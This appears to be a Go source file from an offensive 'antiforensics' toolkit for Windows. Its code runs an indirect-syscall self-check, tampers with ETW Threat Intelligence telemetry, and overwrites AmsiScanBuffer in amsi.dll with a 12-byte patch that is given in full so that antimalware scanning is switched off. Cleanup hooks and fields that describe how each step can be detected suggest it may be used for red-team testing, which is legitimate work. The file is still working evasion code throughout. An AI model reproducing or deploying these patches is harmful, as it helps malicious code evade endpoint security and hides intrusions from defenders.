//go:build windows

package antiforensics

import (
	"fmt"
	"syscall"
)

// deploy applies the Windows layer order:
//  1. indirect syscall readiness + NtClose(0) self-check
//  2. ETW mode 3 (provider-selective, one-shot)
//  3. AMSI 12-byte patch
//
// Cleanup hooks are registered in the reverse order they must run.
func (s *Session) deploy() error {
	if s.Platform != "windows" {
		return fmt.Errorf("windows session cannot deploy platform %q", s.Platform)
	}

	// 1. Indirect syscall readiness and self-check.
	if _, err := ResolveSSN("NtClose"); err != nil {
		return fmt.Errorf("resolve NtClose SSN: %w", err)
	}
	ret, err := CallNt("NtClose", 0)
	if err != nil {
		return fmt.Errorf("indirect NtClose: %w", err)
	}
	if ret != 0xC0000008 {
		return fmt.Errorf("indirect syscall self-check failed: NtClose(0)=0x%x, want STATUS_INVALID_HANDLE (0xC0000008)", ret)
	}
	s.record(Result{Technique: "IndirectSyscall", Applied: true, Detail: "NtClose(0)=0xC0000008"})

	// 2. ETW mode 3.
	provider := s.cfg.ThreatIntelProvider
	if provider == 0 {
		provider = ThreatIntelligenceProviderData1
	}
	r := EnsureETWMode3(provider)
	s.record(r)
	if !r.Applied {
		return fmt.Errorf("etw mode3: %s", r.Detail)
	}
	s.addCleanup(func() Result { return UninstallETWMode3() })

	// 3. AMSI 12-byte patch, restorable on Close.
	if !s.cfg.SkipAMSI {
		ar, cleanup, aerr := patchAMSI12Restorable()
		if aerr != nil {
			// AMSI is not fatal to the session; record why it was skipped.
			s.record(Result{Technique: "AMSI", Mode: "12", Detail: aerr.Error()})
		} else {
			s.record(ar)
			s.addCleanup(cleanup)
		}
	}
	return nil
}

// patchAMSI12Restorable patches AmsiScanBuffer and returns a cleanup hook
// that restores the original 12 bytes. The amsi.dll module handle is held
// until cleanup so the patched address cannot be unmapped underneath us.
func patchAMSI12Restorable() (Result, func() Result, error) {
	r := Result{Technique: "AMSI", Mode: "12"}
	h, err := syscall.LoadLibrary("amsi.dll")
	if err != nil {
		return r, nil, fmt.Errorf("LoadLibrary(amsi.dll): %w", err)
	}
	addr, err := syscall.GetProcAddress(h, "AmsiScanBuffer")
	if err != nil || addr == 0 {
		syscall.FreeLibrary(h)
		return r, nil, fmt.Errorf("AmsiScanBuffer not found: %v", err)
	}
	orig := readBytesAt(addr, 12)
	patch := []byte{0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90}
	if err := writeCode(addr, patch); err != nil {
		syscall.FreeLibrary(h)
		return r, nil, err
	}
	r.Applied = true
	r.Detail = "AmsiScanBuffer patched: 12 bytes (mov eax,0x80070057; ret; 6x nop)"
	r.Observable = "RX->RWX memory operation on AMSI; VirtualProtect sensitive call monitoring"

	cleanup := func() Result {
		cr := Result{Technique: "AMSI", Mode: "12-restore"}
		if err := writeCode(addr, orig); err != nil {
			cr.Detail = err.Error()
		} else {
			cr.Applied = true
			cr.Detail = "AmsiScanBuffer original 12 bytes restored"
		}
		syscall.FreeLibrary(h)
		return cr
	}
	return r, cleanup, nil
}
